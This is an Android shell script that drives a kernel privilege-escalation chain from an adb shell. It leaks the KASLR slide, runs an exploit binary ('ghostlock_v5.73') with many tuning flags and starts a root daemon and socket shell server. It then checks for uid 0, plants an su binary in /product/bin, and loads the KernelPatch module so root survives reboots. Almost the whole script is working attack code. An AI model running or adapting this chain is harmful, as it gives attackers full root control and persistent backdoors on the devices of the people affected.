#!/system/bin/sh
# run_chain.sh —— 人工重放：设备内「按链自动执行」
#   用法（adb shell 里）： sh /data/local/tmp/replay/pack/run_chain.sh
#   链路：pslide3 取 slide → ghostlock_v5.73(S0+KS_PROD) → 等 daemon spawn
#         → 经 daemon(rd.req) 起 shx srv → 从本 shell(uid2000,caps0) 用 shx cli 验 root
#   每轮用唯一命名的日志/mnt 目录（旧日志可能因权限删不掉，避免假命中）。
set -u
BASE=$(cd "$(dirname "$0")" 2>/dev/null && pwd)
[ -n "$BASE" ] || BASE=/data/local/tmp/replay/pack
RUNDIR=/data/local/tmp/replay
TS=$(date +%H%M%S)
LOG=$RUNDIR/selc_$TS.log
MNT=$RUNDIR/mnt_$TS
SHXLOG=$RUNDIR/shx_$TS.log
PSL="$BASE/pslide3"; [ -x "$PSL" ] || PSL=/data/local/tmp/pslide3

echo "== CHAIN START $(date) log=$LOG mnt=$MNT"
rm -rf "$MNT" "$SHXLOG" 2>/dev/null
mkdir -p "$RUNDIR" 2>/dev/null

S=$("$PSL" 2>&1 | sed -n 's/.*best=\([0-9a-fA-Fx]*\).*/\1/p' | head -1)
if [ -z "$S" ]; then echo "CHAIN-RESULT=FAIL(no-slide)"; exit 1; fi
# slide=0 是有效结果（采样 IP == 编译地址），但 ghostlock 对 sl==0 会 KASLR-UNRESOLVED-ABORT
if [ "$S" = "0" ] || [ "$S" = "0x0" ]; then echo "CHAIN-RESULT=RETRY(slide-zero)"; exit 2; fi
echo "[chain] slide=$S"

(
  KS_LIVE=1 KS_PARK=1 KS_NOMO=1 KS_SLIDE="$S" KS_CREDSTAMP=1 KS_CRED=1 KS_COMM=ghostloc \
  KS_MISC1=1 KS_NOCREDOVR=1 KS_NOHEAL1=1 KS_RESTORE=1 KS_SNAP=1 KS_FDS=1 KS_EARLYSELF=1 \
  KS_TRAPFIRST=1 KS_FIN_MIN=1 KS_PERM=1 KS_EARLYBR=1 KS_WSTAMP=1 KS_YIELD=1 KS_FASTYIELD=1 \
  KS_NOSLEEP=1 KS_NOPRINT=1 KS_EARLYFOPS2=1 KS_EARLYMEM=1 KS_SCHED_SELF=1 KS_SCHED_NORMAL=1 \
  KS_IP4STAMP=1 KS_COFF=0x70 KS_WOFF=0x70 KS_V3=1 KS_PRESTAMP=1 KS_PRESTAMP2=1 \
  KS_T_OPEN_SIMPLE=1 KS_PSTAMP_OFF=0x48 KS_NOPAUSED=1 KS_EARLYHEAL=1 KS_QUIET=1 KS_TEXTREAD=1 \
  KS_G1STAMP=1 KS_NOATTR=1 KS_NOSTATUS=1 KS_NOWRITES=1 KS_NOOOPSPANIC=1 KS_APATCH=1 \
  KS_APSKIP=01239: KS_FLUSH0=1 KS_PARK_AFTER_EVIDENCE=1 KS_FOPNULL=1 KS_RL_LIGHT=1 \
  KS_HEAL_NOSNAP=1 KS_NOSIDW=1 KS_MLSAVE=1 KS_MLRESTORE_EARLY=1 KS_PREFORK=1 KS_SKIP_LKM=1 \
  KS_EUIDONLY=1 KS_NOELECT=1 KS_MLSAVE3=1 KS_UNLINKF=1 KS_REBUILD2=1 KS_ADD_ION=1 KS_WALKORIG=1 KS_WRITETEST=1 KS_INSTALL=1 \
  KS_MNTTEST=1 KS_MNTDIR="$MNT" KS_PROD=1 RD_DIR="$BASE" KS_DAEMON=1 KS_FORKCAP=1 \
  KS_FOPNULL_PREINSTALL=1 KS_LOGSYNC=1 KS_LONGSTAMP=1 KS_RETRYSTAMP=1 KS_LOG="$LOG" \
  "$BASE/ghostlock_v5.73" 0xFFFFFFE000000000 0xFFFFFFF000000000
) >/dev/null 2>&1 &

i=0
while [ "$i" -lt 90 ]; do
  grep -aq 'daemon spawn' "$LOG" 2>/dev/null && break
  if [ "$i" -ge 20 ] && ! pidof ghostlock_v5.73 >/dev/null 2>&1; then
    echo "[chain] ghostlock exited without daemon"; break
  fi
  i=$((i+1)); sleep 1
done
if ! grep -aq 'daemon spawn' "$LOG" 2>/dev/null; then
  echo "CHAIN-RESULT=FAIL(no-daemon)"
  echo "-- log tail:"; tail -6 "$LOG" 2>/dev/null
  exit 1
fi
DPID=$(grep -a 'daemon spawn' "$LOG" | sed -n 's/.*daemon spawn pid=\([0-9]*\).*/\1/p' | tail -1)
echo "[chain] daemon spawn pid=$DPID"

# start shx srv through the root daemon (rd.req)
printf '( %s/shx srv > %s 2>&1 & )\n' "$BASE" "$SHXLOG" > "$MNT/rd.req.tmp"
mv "$MNT/rd.req.tmp" "$MNT/rd.req"

# wait until the socket actually accepts (poll with a real client)
ok=0; i=0
while [ "$i" -lt 60 ]; do
  if "$BASE/shx" cli -c true >/dev/null 2>&1; then ok=1; break; fi
  i=$((i+1)); sleep 1
done
SHXP=$(ps -A 2>/dev/null | awk '$9=="shx"{print $2}' | head -1)
echo "[chain] shx ready=$ok pid=${SHXP:-none} (wait ${i}s)"
if [ "$ok" != "1" ]; then
  echo "CHAIN-RESULT=FAIL(no-shx) daemon=$DPID"
  tail -3 "$SHXLOG" 2>/dev/null
  exit 1
fi

# install the renamed client as su_ns into the /product/bin overlay (+ /data/local/tmp)
cp "$BASE/su_ns" /product/bin/su_ns 2>/dev/null && chmod 755 /product/bin/su_ns 2>/dev/null
cp "$BASE/su_ns" /data/local/tmp/su_ns 2>/dev/null; chmod 755 /data/local/tmp/su_ns 2>/dev/null
echo "[chain] su_ns: $(ls -l /product/bin/su_ns 2>&1 | head -1)"

# verify through the socket from this adb-shell context (uid 2000, caps 0)
OUT=$("$BASE/shx" cli -c 'tty; id; echo REPLAY-OK' 2>&1)
echo "$OUT"
OUT2=$(/product/bin/su_ns -c 'id' 2>&1 | head -1)
echo "[chain] su_ns id: $OUT2"
case "$OUT" in
  *"uid=0(root)"*"REPLAY-OK"*)
    case "$OUT2" in *"uid=0(root)"*) : ;;
      *) echo "CHAIN-RESULT=FAIL(su_ns) daemon=$DPID shx=$SHXP log=$LOG"; exit 1;; esac;;
  *) echo "CHAIN-RESULT=FAIL(verify) daemon=$DPID shx=$SHXP log=$LOG"; exit 1;;
esac


# ---- cross-reboot authorization persistence test: DO NOT touch /data/adb ----
#    Precondition: a non-default app was granted in the superuser page on the
#    previous boot (the manager writes /data/adb/ap/package_config).
NS=/product/bin/su_ns
echo "[persist] /data/adb is kept; package_config:"
$NS -c 'cat /data/adb/ap/package_config' 2>&1 | head -10
$NS -c 'test -x /data/adb/apd' || { echo "PERSIST-CHAIN=FAIL(no-persisted-apd)"; exit 1; }
# official late-load; LKM init auto-loads /data/adb/ap/su_path + package_config
$NS -c "/data/adb/apd late-load --module $BASE/late/kernelpatch.ko --package-name apd-no-manager" >/dev/null 2>&1
i=0; while [ "$i" -lt 300 ]; do [ -e /sys/module/kernelpatch ] && break; i=$((i + 1)); sleep 0.1; done
[ -e /sys/module/kernelpatch ] || { echo "PERSIST-CHAIN=FAIL(no-lkm)"; exit 1; }
$NS -c "$BASE/late/sctool reset /system/bin/su" >/dev/null 2>&1
i=0; while [ "$i" -lt 20 ]; do [ "$(getenforce 2>/dev/null)" = "Enforcing" ] && break; i=$((i + 1)); sleep 1; done
# remove our chain-mounted old su (not under /data/adb) so the official su resolves
$NS -c 'rm -f /product/bin/su' >/dev/null 2>&1
sleep 1
echo "[persist] dmesg (LKM auto-loaded allowlist + su path):"
su -c 'dmesg 2>/dev/null | grep -aE "loading package_config|package_config loaded|allow uid|su path reset|KernelPatch LKM ready" | tail -14' 2>&1
echo "[persist] su check:"
su -c 'id; cat /proc/self/attr/current' 2>&1 | head -3
am force-stop me.bmax.apatch >/dev/null 2>&1 || true
am start -n me.bmax.apatch/.ui.MainActivity >/dev/null 2>&1 || true
sleep 3
echo "MANAGER-PID=$(pidof me.bmax.apatch 2>/dev/null | head -1)"
echo "PERSIST-CHAIN=OK"
